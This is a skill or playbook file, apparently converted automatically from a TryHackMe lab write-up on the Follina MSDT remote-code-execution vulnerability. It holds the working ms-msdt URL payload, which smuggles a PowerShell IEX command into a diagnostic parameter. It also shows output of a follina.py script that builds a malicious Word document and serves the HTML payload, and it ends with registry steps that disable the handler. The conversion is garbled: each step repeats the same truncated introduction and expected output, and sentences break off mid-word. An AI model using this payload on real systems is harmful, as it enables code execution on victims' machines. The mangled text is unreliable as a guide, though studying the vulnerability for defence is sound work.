---
id: challenge-follina-msdt-0ce05a
name: Follina MSDT
description: Microsoft explains that “a remote code execution vulnerability exists when MSDT is called using the URL protocol from a calling application such as Word. An attacker who successfully exploits this vulnerability can run arbitrary code with the privileges of the calling application. The attacker can then install programs, view, change, or delete data, or create new accounts in the context allowed by the user’s rights” Learning Objectives: In this room, we will explore what the Microsoft Support Diagnostic Tool is and the discovered vulnerability that it has. In the process, we will be able to ex
category: misc
triggers: [follina msdt, encoding, unknown, follina, msdt]
tools: [curl, netcat, python, file, john]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-06804601911b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Follina MSDT

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-06804601911b.json` (`TECH-6B20065A6D8D4E97`)
**Source validation:** `imported`

## When to use

- Follina MSDT
- encoding
- Unknown

## Steps

### 1. Exploiting the Follina Windows Vulnerability

Click the Start Machine button on this task before continuing. The machine will be available on your web browser, in split-screen view. Before we do any exploitation in the machine, let’s first try and make sense of the baseline processes of the machine. It is in having a sense of normalcy that we’d be able to spot minute changes later on that may consequently reveal malicious activity by a threat actor in our environment. The process explorer from sysinternals has already been downloaded and pi Documented artifact: //AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA should be repeated >60 times window.location.href = "ms-msdt:/id PCWDiagnostic /skip force /param \"IT_RebrowseForFile=cal?c IT_SelectProgram=NotListed IT_BrowseForFile=h$(IEX('calc.exe'))i/../../../../../../../../../../../../../../Windows/System32/mpsigstub.exe \"";

**Expected:** Launch the exploit root@attackbox:~/Rooms/Follina-MSDT# python3.9 follina.py [+] copied staging doc /tmp/[random string] [+] created maldoc ./follina.doc [+] serving html payload on :8000 ... using attackbox later on my machine root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py [+] copied staging doc /tmp/lex0kznd [+] created maldoc ./follina.doc [+] serving html payload on :8000 root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python -m http.server 3456 Serving HTTP on 0.0.0.0 port 3456 (h

### 2. Exploiting the Follina Windows Vulnerability (command 2)

Click the Start Machine button on this task before continuing. The machine will be available on your web browser, in split-screen view. Before we do any exploitation in the machine, let’s first try and make sense of the baseline processes of the machine. It is in having a sense of normalcy that we’d be able to spot minute changes later on that may consequently reveal malicious activity by a threat actor in our environment. The process explorer from sysinternals has already been downloaded and pi Documented artifact: msdt-follina root@attackbox:~# cd ~/Rooms/Follina-MSDT

**Expected:** Launch the exploit root@attackbox:~/Rooms/Follina-MSDT# python3.9 follina.py [+] copied staging doc /tmp/[random string] [+] created maldoc ./follina.doc [+] serving html payload on :8000 ... using attackbox later on my machine root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py [+] copied staging doc /tmp/lex0kznd [+] created maldoc ./follina.doc [+] serving html payload on :8000 root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python -m http.server 3456 Serving HTTP on 0.0.0.0 port 3456 (h

### 3. Exploiting the Follina Windows Vulnerability (command 3)

Click the Start Machine button on this task before continuing. The machine will be available on your web browser, in split-screen view. Before we do any exploitation in the machine, let’s first try and make sense of the baseline processes of the machine. It is in having a sense of normalcy that we’d be able to spot minute changes later on that may consequently reveal malicious activity by a threat actor in our environment. The process explorer from sysinternals has already been downloaded and pi Documented artifact: Simple HTTP Server root@attackbox:~# cd ~/Rooms/Follina-MSDT root@attackbox:~/Rooms/Follina-MSDT# python -m http.server 3456 Serving HTTP on 0.0.0.0 port 3456 (http://0.0.0.0:3456/) ...

**Expected:** Launch the exploit root@attackbox:~/Rooms/Follina-MSDT# python3.9 follina.py [+] copied staging doc /tmp/[random string] [+] created maldoc ./follina.doc [+] serving html payload on :8000 ... using attackbox later on my machine root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python3.9 follina.py [+] copied staging doc /tmp/lex0kznd [+] created maldoc ./follina.doc [+] serving html payload on :8000 root@ip-10-10-1-188:~/Rooms/Follina-MSDT# python -m http.server 3456 Serving HTTP on 0.0.0.0 port 3456 (h

### 4. Remediation

The patch for this vulnerability is in the June 2022 cumulative Windows Updates. It is imperative that users install these updates to be protected from the vulnerability. You can either do this manually every so often, which isn’t very efficient and prone to be forgotten, or you can opt to automate checking and installation of updates. Nowadays it’s as easy as typing “updates” in the search bar and it will immediately bring you to the updates section of the computer’s settings. Disable MSDT URL Documented artifact: Microsoft Windows [Version 10.0.17763.737] (c) 2018 Microsoft Corporation. All rights reserved. C:\Users\Administrator>cd Desktop C:\Users\Administrator\Desktop>reg query HKEY_CLASSES_ROOT\ms-msdt HKEY_CLASSES_ROOT\ms-msdt (Default) REG_SZ URL:ms-msdt EditFlags REG_DWORD 0x200000 URL Protocol REG_SZ HKEY_CLASSES_ROOT\ms-msdt\shell C:\Users\Administrator\Desktop>reg export HKEY_CLASSES_ROOT\ms-msdt ms-msdt_backup The operation completed successfully. C:\Users\Administrator\De

**Expected:** ms-msdt url backup and deletion Microsoft Windows [Version] (c) 2018 Microsoft Corporation. All rights reserved. C:\Users\Administrator> cd Desktop C:\Users\Administrator\Desktop> reg query HKEY_CLASSES_ROOT\ms-msdt HKEY_CLASSES_ROOT\ms-msdt [...] HKEY_CLASSES_ROOT\ms-msdt\shell C:\Users\Administrator\Desktop> reg export HKEY_CLASSES_ROOT\ms-msdt ms-msdt_backup The operation completed successfully. C:\Users\Administrator\Desktop> reg delete HKEY_CLASSES_ROOT\ms-msdt /f The operation completed su

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
